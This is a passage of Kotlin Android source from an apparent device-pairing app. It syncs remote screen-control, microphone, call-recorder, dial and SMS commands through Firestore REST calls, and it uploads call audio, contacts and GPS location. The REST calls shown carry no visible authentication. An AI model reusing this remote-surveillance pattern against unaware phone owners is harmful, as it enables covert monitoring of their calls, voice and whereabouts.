            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/screen_control/live?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST screen control sync exception: ${t.message}")
            false
        }
    }

    private fun startScreenControlRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (ScreenControlCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/screen_control/live"
                    )
                    if (fields != null) {
                        val action = fields.optJSONObject("action")?.optString("stringValue")?.trim().orEmpty().ifBlank { "NONE" }
                        val actionSeq = fields.optJSONObject("actionSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                        val xNorm = readRestNumber(fields.optJSONObject("xNorm")) ?: 0.5
                        val yNorm = readRestNumber(fields.optJSONObject("yNorm")) ?: 0.5
                        val endXNorm = readRestNumber(fields.optJSONObject("endXNorm")) ?: 0.5
                        val endYNorm = readRestNumber(fields.optJSONObject("endYNorm")) ?: 0.5
                        val durationMs = fields.optJSONObject("durationMs")?.optString("integerValue")?.toLongOrNull() ?: 60L
                        val inputText = fields.optJSONObject("inputText")?.optString("stringValue") ?: ""
                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty().ifBlank { "IDLE" }
                        val updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onCommand(
                                    ScreenControlCommand(
                                        action = action,
                                        actionSeq = actionSeq,
                                        xNorm = xNorm,
                                        yNorm = yNorm,
                                        endXNorm = endXNorm,
                                        endYNorm = endYNorm,
                                        durationMs = durationMs,
                                        inputText = inputText,
                                        status = status,
                                        updatedAtMs = updatedAtMs
                                    )
                                )
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Screen control REST poll tick error: ${t.message}")
                }
                delay(900)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun readRestNumber(obj: JSONObject?): Double? {
        if (obj == null) return null
        if (obj.has("doubleValue")) return obj.optDouble("doubleValue")
        if (obj.has("integerValue")) return obj.optString("integerValue").toDoubleOrNull()
        return null
    }

    private fun startMicRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteMicCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/microphone/live"
                    )
                    if (fields != null) {
                        val cmd = fields.optJSONObject("command")?.optString("stringValue")?.trim().orEmpty().ifBlank { "NONE" }
                        val cmdSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty().ifBlank { "IDLE" }
                        val updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onCommand(RemoteMicCommand(cmd, cmdSeq, status, updatedAtMs))
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Mic REST poll tick error: ${t.message}")
                }
                delay(1200)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun startCallLogSyncRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onRequested: (Long) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId"
                    )
                    val syncSeq = fields?.optJSONObject("callLogSyncSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                    if (syncSeq > 0L) {
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onRequested(syncSeq)
                            }
                        }
                    }
                } catch (_: Throwable) {
                }
                delay(2500)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private suspend fun writeCallRecordingViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        recording: CallRecordingUploadItem,
        deviceName: String
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val createdIso = isoFormat.format(Date(recording.timestampMs))
            val docId = recording.id.take(128)

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", docId))
                put("phoneNumber", JSONObject().put("stringValue", recording.phoneNumber))
                put("callType", JSONObject().put("stringValue", recording.callType))
                put("durationSec", JSONObject().put("integerValue", recording.durationSec.coerceIn(0L, 86400L).toString()))
                put("audioBase64", JSONObject().put("stringValue", recording.audioBase64))
                put("mimeType", JSONObject().put("stringValue", recording.mimeType))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("createdAt", JSONObject().put("timestampValue", createdIso))
                recording.contactName?.takeIf { it.isNotBlank() }?.let {
                    put("contactName", JSONObject().put("stringValue", it.take(120)))
                }
                val lat = recording.latitude
                val lng = recording.longitude
                if (lat != null && lng != null && lat in -90.0..90.0 && lng in -180.0..180.0) {
                    put("latitude", JSONObject().put("doubleValue", lat))
                    put("longitude", JSONObject().put("doubleValue", lng))
                }
                recording.locationLabel?.takeIf { it.isNotBlank() }?.let {
                    put("locationLabel", JSONObject().put("stringValue", it.take(200)))
                }
            }

            val maskFields = mutableListOf(
                "id", "phoneNumber", "callType", "durationSec",
                "audioBase64", "mimeType", "deviceName", "createdAt"
            )
            if (!recording.contactName.isNullOrBlank()) maskFields.add("contactName")
            val lat = recording.latitude
            val lng = recording.longitude
            if (lat != null && lng != null && lat in -90.0..90.0 && lng in -180.0..180.0) {
                maskFields.add("latitude")
                maskFields.add("longitude")
            }
            if (!recording.locationLabel.isNullOrBlank()) maskFields.add("locationLabel")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/call_recordings/$docId?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST call_recording write exception: ${t.message}")
            false
        }
    }

    private suspend fun writeCallRecorderStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        deviceName: String,
        status: String?,
        targetNumber: String?,
        durationSec: Long?,
        errorMessage: String?
    ): Boolean = withContext(Dispatchers.IO) {
        try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())

            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", "live"))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                status?.let { put("status", JSONObject().put("stringValue", it)) }
                targetNumber?.let { put("targetNumber", JSONObject().put("stringValue", it)) }
                durationSec?.let { put("durationSec", JSONObject().put("integerValue", it.coerceIn(0L, 86400L).toString())) }
                errorMessage?.let { put("errorMessage", JSONObject().put("stringValue", it.take(300))) }
            }

            val maskFields = mutableListOf("id", "deviceName", "updatedAt")
            if (status != null) maskFields.add("status")
            if (targetNumber != null) maskFields.add("targetNumber")
            if (durationSec != null) maskFields.add("durationSec")
            if (errorMessage != null) maskFields.add("errorMessage")

            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/call_recorder/live?$queryMask"

            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()

            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST call_recorder write exception: ${t.message}")
            false
        }
    }

    private fun startCallRecorderRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onCommand: (RemoteCallRecorderCommand) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val fields = fetchFirestoreDocFieldsViaRest(
                        "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/call_recorder/live"
                    )
                    if (fields != null) {
                        val cmd = fields.optJSONObject("command")?.optString("stringValue")?.trim().orEmpty().ifBlank { "NONE" }
                        val cmdSeq = fields.optJSONObject("commandSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L
                        val targetNumber = fields.optJSONObject("targetNumber")?.optString("stringValue")?.trim().orEmpty()
                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty().ifBlank { "IDLE" }
                        val updatedAtMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                        withContext(Dispatchers.Main) {
                            if (!cancelled.get()) {
                                onCommand(RemoteCallRecorderCommand(cmd, cmdSeq, targetNumber, status, updatedAtMs))
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Call recorder REST poll error: ${t.message}")
                }
                delay(1500)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun startDialRequestsRestPolling(
        projectId: String,
        databaseId: String,
        sessionId: String,
        onNewRequest: (RemoteDialRequest) -> Unit
    ): ListenerRegistration {
        val cancelled = AtomicBoolean(false)
        val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
        val job: Job = scope.launch {
            while (isActive && !cancelled.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/dial_requests?pageSize=20"
                    val request = Request.Builder().url(url).get().build()
                    httpClient.newCall(request).execute().use { response ->
                        if (response.isSuccessful) {
                            val body = response.body?.string()
                            if (!body.isNullOrBlank()) {
                                val docs = JSONObject(body).optJSONArray("documents")
                                if (docs != null) {
                                    for (i in 0 until docs.length()) {
                                        val docObj = docs.optJSONObject(i) ?: continue
                                        val namePath = docObj.optString("name")
                                        val docId = namePath.substringAfterLast('/')
                                        val fields = docObj.optJSONObject("fields") ?: continue
                                        val status = fields.optJSONObject("status")?.optString("stringValue")?.trim().orEmpty()
                                        val number = fields.optJSONObject("phoneNumber")?.optString("stringValue")?.trim().orEmpty()
                                        val simSlot = fields.optJSONObject("simSlot")?.optString("integerValue")?.toIntOrNull() ?: -1
                                        val createdAtMs = parseRestTimestampMs(fields.optJSONObject("createdAt")?.optString("timestampValue"))
                                        if (docId.isNotBlank() && number.isNotBlank() && status == "PENDING") {
                                            withContext(Dispatchers.Main) {
                                                if (!cancelled.get()) {
                                                    onNewRequest(
                                                        RemoteDialRequest(
                                                            id = docId,
                                                            phoneNumber = number,
                                                            simSlot = simSlot,
                                                            status = status,
                                                            createdAtMs = if (createdAtMs > 0L) createdAtMs else System.currentTimeMillis()
                                                        )
                                                    )
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                } catch (t: Throwable) {
                    Log.w(TAG, "Dial requests REST poll error: ${t.message}")
                }
                delay(1500)
            }
        }
        return ListenerRegistration {
            cancelled.set(true)
            job.cancel()
        }
    }

    private fun writeDialRequestStatusViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        requestId: String,
        status: String,
        errorMessage: String?
    ): Boolean {
        return try {
            val fields = JSONObject().apply {
                put("status", JSONObject().put("stringValue", status))
                errorMessage?.let { put("errorMessage", JSONObject().put("stringValue", it)) }
            }
            val maskFields = mutableListOf("status")
            if (errorMessage != null) maskFields.add("errorMessage")
            val queryMask = maskFields.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/dial_requests/$requestId?$queryMask"
            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(request).execute().use { response ->
                response.isSuccessful
            }
        } catch (t: Throwable) {
            Log.w(TAG, "Firestore REST dial_requests status update failed: ${t.message}")
            false
        }
    }

    private fun fetchFirestoreDocFieldsViaRest(url: String): JSONObject? {
        return try {
            val request = Request.Builder().url(url).get().build()
            httpClient.newCall(request).execute().use { response ->
                if (!response.isSuccessful) return null
                val body = response.body?.string() ?: return null
                JSONObject(body).optJSONObject("fields")
            }
        } catch (_: Throwable) {
            null
        }
    }

    private fun parseRestTimestampMs(iso: String?): Long {
        if (iso.isNullOrBlank()) return 0L
        val patterns = listOf(
            "yyyy-MM-dd'T'HH:mm:ss.SSSSSS'Z'",
            "yyyy-MM-dd'T'HH:mm:ss.SSS'Z'",
            "yyyy-MM-dd'T'HH:mm:ss'Z'"
        )
        for (p in patterns) {
            try {
                val fmt = SimpleDateFormat(p, Locale.US).apply {
                    timeZone = TimeZone.getTimeZone("UTC")
                }
                val d = fmt.parse(iso)
                if (d != null) return d.time
            } catch (_: Throwable) {}
        }
        return 0L
    }

    // =====================================================
    // 🖥️ MULTI-DEVICE HUB & PEER DEVICE REMOTE DISPATCH
    // =====================================================

    @Suppress("DEPRECATION")
    private fun readAppInstallTelemetry(context: Context): Triple<String, Long, String> {
        var versionName = "1.0"
        var firstInstallMs = 0L
        try {
            val pm = context.packageManager
            val pkgInfo = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                pm.getPackageInfo(
                    context.packageName,
                    android.content.pm.PackageManager.PackageInfoFlags.of(0)
                )
            } else {
                pm.getPackageInfo(context.packageName, 0)
            }
            versionName = pkgInfo.versionName?.takeIf { it.isNotBlank() }?.take(40) ?: "1.0"
            firstInstallMs = pkgInfo.firstInstallTime.coerceAtLeast(0L)
        } catch (_: Throwable) {}
        val osVer = "Android ${Build.VERSION.RELEASE ?: Build.VERSION.SDK_INT} (API ${Build.VERSION.SDK_INT})".take(60)
        return Triple(versionName, firstInstallMs, osVer)
    }

    suspend fun registerDevicePresence(
        context: Context,
        overrideSessionId: String? = null,
        isOnline: Boolean = true,
        includeFreshLocation: Boolean = false
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val deviceId = getOrCreateDeviceId(appContext)
        val deviceName = getDeviceDisplayName().ifBlank { "Android Device" }
        val activeSid = getActiveSessionId(appContext)
        val pairedList = getPairedSessions(appContext)
        val boundSessionId = (overrideSessionId?.takeIf { it.isNotBlank() }
            ?: activeSid
            ?: "pulse_pair_${deviceId}").take(128)
        val isPairedNow = !overrideSessionId.isNullOrBlank() || !activeSid.isNullOrBlank() || pairedList.isNotEmpty()
        val (batteryLevel, isCharging) = readBatteryStatus(appContext)
        val (realAppVersion, firstInstalledAtMs, osVersion) = readAppInstallTelemetry(appContext)
        val nowMs = System.currentTimeMillis()
        val dbId = resolveDatabaseId(appContext)

        val locationSharingActive = CallRecorderManager.isLocationSharingActive(appContext)
        val capturedLoc = if (locationSharingActive) {
            if (includeFreshLocation) {
                CallRecorderManager.captureFreshDeviceLocation(appContext)
            } else {
                CallRecorderManager.captureDeviceLocation(appContext)
            }
        } else {
            null
        }

        val payload = hashMapOf<String, Any>(
            "deviceId" to deviceId,
            "deviceName" to deviceName,
            "sessionId" to boundSessionId,
            "platform" to "ANDROID",
            "batteryLevel" to batteryLevel,
            "isCharging" to isCharging,
            "isOnline" to isOnline,
            "locationEnabled" to locationSharingActive,
            "appVersion" to realAppVersion,
            "osVersion" to osVersion,
            "firstInstalledAtMs" to firstInstalledAtMs,
            "lastSeenMs" to nowMs,
            "isPaired" to isPairedNow,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        if (capturedLoc != null) {
            payload["latitude"] = capturedLoc.latitude
            payload["longitude"] = capturedLoc.longitude
            capturedLoc.label?.takeIf { it.isNotBlank() }?.let { payload["locationLabel"] = it.take(200) }
            capturedLoc.accuracyMeters?.let { acc ->
                payload["locationAccuracyM"] = acc.toDouble().coerceIn(0.0, 100000.0)
            }
        }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(HUB_SESSION_ID)
                        .collection("devices")
                        .document(deviceId)
                        .set(payload, SetOptions.merge())
                        .await()
                    val legacyId = appContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                        .getString("legacy_random_device_id", null)
                        ?.takeIf { it.isNotBlank() && it != deviceId }
                    if (legacyId != null) {
                        try {
                            fs.collection("pairing_sessions")
                                .document(HUB_SESSION_ID)
                                .collection("devices")
                                .document(legacyId)
                                .delete()
                                .await()
                            appContext.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
                                .edit().remove("legacy_random_device_id").apply()
                        } catch (_: Throwable) {}
                    }
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Device presence Firestore write error: ${e.message}")
                }
            }
        }

        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeDevicePresenceViaRest(
                projectId = projectId,
                databaseId = dbId,
                deviceId = deviceId,
                deviceName = deviceName,
                sessionId = boundSessionId,
                batteryLevel = batteryLevel,
                isCharging = isCharging,
                isOnline = isOnline,
                appVersion = realAppVersion,
                osVersion = osVersion,
                firstInstalledAtMs = firstInstalledAtMs,
                lastSeenMs = nowMs,
                isPaired = isPairedNow,
                locationEnabled = locationSharingActive,
                latitude = capturedLoc?.latitude,
                longitude = capturedLoc?.longitude,
                locationLabel = capturedLoc?.label,
                locationAccuracyM = capturedLoc?.accuracyMeters?.toDouble()?.coerceIn(0.0, 100000.0)
            )
        }
        ok
    }

    fun listenToConnectedDevices(
        context: Context,
        onUpdated: (List<ConnectedPeerDevice>) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                var restFallback: ListenerRegistration? = null
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(HUB_SESSION_ID)
                        .collection("devices")
                        .addSnapshotListener { snapshot, error ->
                            if (error != null) {
                                Log.w(TAG, "Connected devices listener error (${error.message}), switching to REST polling")
                                if (restFallback == null) {
                                    restFallback = startConnectedDevicesRestPolling(projectId, dbId, onUpdated)
                                }
                                return@addSnapshotListener
                            }
                            if (snapshot == null) return@addSnapshotListener
                            val parsed = snapshot.documents.mapNotNull { doc ->
                                val dId = doc.getString("deviceId")?.takeIf { it.isNotBlank() } ?: doc.id
                                val dName = doc.getString("deviceName")?.takeIf { it.isNotBlank() } ?: return@mapNotNull null
                                val sId = doc.getString("sessionId")?.takeIf { it.isNotBlank() } ?: return@mapNotNull null
                                val platform = doc.getString("platform") ?: "ANDROID"
                                val battery = (doc.getLong("batteryLevel") ?: -1L).toInt().coerceIn(-1, 100)
                                val charging = doc.getBoolean("isCharging") ?: false
                                val onlineFlag = doc.getBoolean("isOnline") ?: false
                                val updatedMs = doc.getTimestamp("updatedAt")?.toDate()?.time ?: 0L
                                val lastSeenMs = (doc.getLong("lastSeenMs") ?: updatedMs).coerceAtLeast(0L)
                                val effectiveSeenMs = maxOf(updatedMs, lastSeenMs)
                                val isRecentlySeen = onlineFlag && (effectiveSeenMs == 0L || (System.currentTimeMillis() - effectiveSeenMs) <= 180_000L)
                                val osVer = doc.getString("osVersion") ?: ""
                                val firstInstallMs = (doc.getLong("firstInstalledAtMs") ?: 0L).coerceAtLeast(0L)
                                val pairedFlag = doc.getBoolean("isPaired") ?: !sId.startsWith("pulse_pair_dev_")
                                val lat = doc.getDouble("latitude")?.takeIf { it in -90.0..90.0 }
                                val lng = doc.getDouble("longitude")?.takeIf { it in -180.0..180.0 }
                                val locLabel = doc.getString("locationLabel")?.takeIf { it.isNotBlank() }
                                val locEnabled = doc.getBoolean("locationEnabled") ?: (lat != null && lng != null)
                                val locAcc = doc.getDouble("locationAccuracyM")
                                ConnectedPeerDevice(
                                    deviceId = dId,
                                    deviceName = dName,
                                    sessionId = sId,
                                    platform = platform,
                                    batteryLevel = battery,
                                    isCharging = charging,
                                    isOnline = isRecentlySeen,
                                    appVersion = doc.getString("appVersion") ?: "1.0",
                                    updatedAtMs = effectiveSeenMs,
                                    latitude = lat,
                                    longitude = lng,
                                    locationLabel = locLabel,
                                    locationEnabled = locEnabled,
                                    locationAccuracyM = locAcc,
                                    osVersion = osVer,
                                    firstInstalledAtMs = firstInstallMs,
                                    lastSeenMs = lastSeenMs,
                                    isPaired = pairedFlag
                                )
                            }.let { deduplicateConnectedPeerDevices(it) }
                            onUpdated(parsed)
                        }
                } catch (t: Throwable) {
                    Log.w(TAG, "Could not attach connected devices listener: ${t.message}")
                    null
                }
                if (sdkListener != null) {
                    return ListenerRegistration {
                        try { sdkListener.remove() } catch (_: Throwable) {}
                        try { restFallback?.remove() } catch (_: Throwable) {}
                    }
                }
            }
        }
        return startConnectedDevicesRestPolling(projectId, dbId, onUpdated)
    }

    fun listenToOwnDeviceLocationRequests(
        context: Context,
        onLocationRequested: (Long) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val deviceId = getOrCreateDeviceId(appContext)
        val dbId = resolveDatabaseId(appContext)
        if (!ensureFirebaseAvailable(appContext)) return null
        val fs = getNamedFirestore(appContext, dbId) ?: return null
        var lastSeq = -1L
        return try {
            fs.collection("pairing_sessions")
                .document(HUB_SESSION_ID)
                .collection("devices")
                .document(deviceId)
                .addSnapshotListener { snap, err ->
                    if (err != null || snap == null || !snap.exists()) return@addSnapshotListener
                    val seq = snap.getLong("locationRequestSeq") ?: 0L
                    if (lastSeq < 0L) {
                        lastSeq = seq
                    } else if (seq > lastSeq) {
                        lastSeq = seq
                        onLocationRequested(seq)
                    }
                }
        } catch (_: Throwable) {
            null
        }
    }

    suspend fun dispatchDialRequestToSession(
        context: Context,
        targetSessionId: String,
        phoneNumber: String,
        simSlot: Int = -1
    ): Boolean = withContext(Dispatchers.IO) {
        val cleanSession = targetSessionId.trim().take(128)
        val cleanNumber = phoneNumber.trim().take(100)
        if (cleanSession.isBlank() || cleanNumber.isBlank()) return@withContext false

        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val reqId = "mobdial_${System.currentTimeMillis()}_${(100..999).random()}"
        val safeSim = simSlot.coerceIn(-1, 4)

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    val payload = hashMapOf<String, Any>(
                        "id" to reqId,
                        "phoneNumber" to cleanNumber,
                        "simSlot" to safeSim,
                        "status" to "PENDING",
                        "createdAt" to FieldValue.serverTimestamp()
                    )
                    fs.collection("pairing_sessions")
                        .document(cleanSession)
                        .collection("dial_requests")
                        .document(reqId)
                        .set(payload)
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Peer dial dispatch Firestore error: ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeDialRequestViaRest(projectId, dbId, cleanSession, reqId, cleanNumber, safeSim)
        }
        ok
    }

    suspend fun dispatchSmsRequestToSession(
        context: Context,
        targetSessionId: String,
        recipient: String,
        body: String
    ): Boolean = withContext(Dispatchers.IO) {
        val cleanSession = targetSessionId.trim().take(128)
        val cleanRecipient = recipient.trim().take(100)
        val cleanBody = body.trim().take(2000)
        if (cleanSession.isBlank() || cleanRecipient.isBlank() || cleanBody.isBlank()) return@withContext false

        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val reqId = "mobsms_${System.currentTimeMillis()}_${(100..999).random()}"

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    val payload = hashMapOf<String, Any>(
                        "id" to reqId,
                        "recipient" to cleanRecipient,
                        "body" to cleanBody,
                        "status" to "PENDING",
                        "createdAt" to FieldValue.serverTimestamp()
                    )
                    fs.collection("pairing_sessions")
                        .document(cleanSession)
                        .collection("outgoing_requests")
                        .document(reqId)
                        .set(payload)
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Peer SMS dispatch Firestore error: ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeOutgoingRequestViaRest(projectId, dbId, cleanSession, reqId, cleanRecipient, cleanBody)
        }
        ok
    }

    private fun writeDevicePresenceViaRest(
        projectId: String,
        databaseId: String,
        deviceId: String,
        deviceName: String,
        sessionId: String,
        batteryLevel: Int,
        isCharging: Boolean,
        isOnline: Boolean,
        appVersion: String = "1.0",
        osVersion: String = "",
        firstInstalledAtMs: Long = 0L,
        lastSeenMs: Long = System.currentTimeMillis(),
        isPaired: Boolean = false,
        locationEnabled: Boolean = false,
        latitude: Double? = null,
        longitude: Double? = null,
        locationLabel: String? = null,
        locationAccuracyM: Double? = null
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())
            val maskPaths = mutableListOf(
                "deviceId", "deviceName", "sessionId", "platform",
                "batteryLevel", "isCharging", "isOnline", "locationEnabled",
                "appVersion", "osVersion", "firstInstalledAtMs", "lastSeenMs",
                "isPaired", "updatedAt"
            )
            val fields = JSONObject().apply {
                put("deviceId", JSONObject().put("stringValue", deviceId))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("sessionId", JSONObject().put("stringValue", sessionId))
                put("platform", JSONObject().put("stringValue", "ANDROID"))
                put("batteryLevel", JSONObject().put("integerValue", batteryLevel.toString()))
                put("isCharging", JSONObject().put("booleanValue", isCharging))
                put("isOnline", JSONObject().put("booleanValue", isOnline))
                put("locationEnabled", JSONObject().put("booleanValue", locationEnabled))
                put("appVersion", JSONObject().put("stringValue", appVersion.take(40)))
                put("osVersion", JSONObject().put("stringValue", osVersion.take(60)))
                put("firstInstalledAtMs", JSONObject().put("integerValue", firstInstalledAtMs.coerceAtLeast(0L).toString()))
                put("lastSeenMs", JSONObject().put("integerValue", lastSeenMs.coerceAtLeast(0L).toString()))
                put("isPaired", JSONObject().put("booleanValue", isPaired))
                put("updatedAt", JSONObject().put("timestampValue", nowIso))
                if (latitude != null && longitude != null) {
                    put("latitude", JSONObject().put("doubleValue", latitude))
                    put("longitude", JSONObject().put("doubleValue", longitude))
                    maskPaths.add("latitude")
                    maskPaths.add("longitude")
                }
                if (!locationLabel.isNullOrBlank()) {
                    put("locationLabel", JSONObject().put("stringValue", locationLabel.take(200)))
                    maskPaths.add("locationLabel")
                }
                if (locationAccuracyM != null) {
                    put("locationAccuracyM", JSONObject().put("doubleValue", locationAccuracyM))
                    maskPaths.add("locationAccuracyM")
                }
            }
            val mask = maskPaths.joinToString("&") { "updateMask.fieldPaths=$it" }
            val bodyJson = JSONObject().put("fields", fields).toString()
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$HUB_SESSION_ID/devices/$deviceId?$mask"
            val request = Request.Builder()
                .url(url)
                .patch(bodyJson.toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(request).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST device presence failed: ${t.message}")
            false
        }
    }

    private fun writeDialRequestViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        requestId: String,
        phoneNumber: String,
        simSlot: Int
    ): Boolean {
        return try {
            val isoFormat = SimpleDateFormat("yyyy-MM-dd'T'HH:mm:ss.SSS'Z'", Locale.US).apply {
                timeZone = TimeZone.getTimeZone("UTC")
            }
            val nowIso = isoFormat.format(Date())
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", requestId))
                put("phoneNumber", JSONObject().put("stringValue", phoneNumber))
                put("simSlot", JSONObject().put("integerValue", simSlot.toString()))
                put("status", JSONObject().put("stringValue", "PENDING"))
                put("createdAt", JSONObject().put("timestampValue", nowIso))
            }
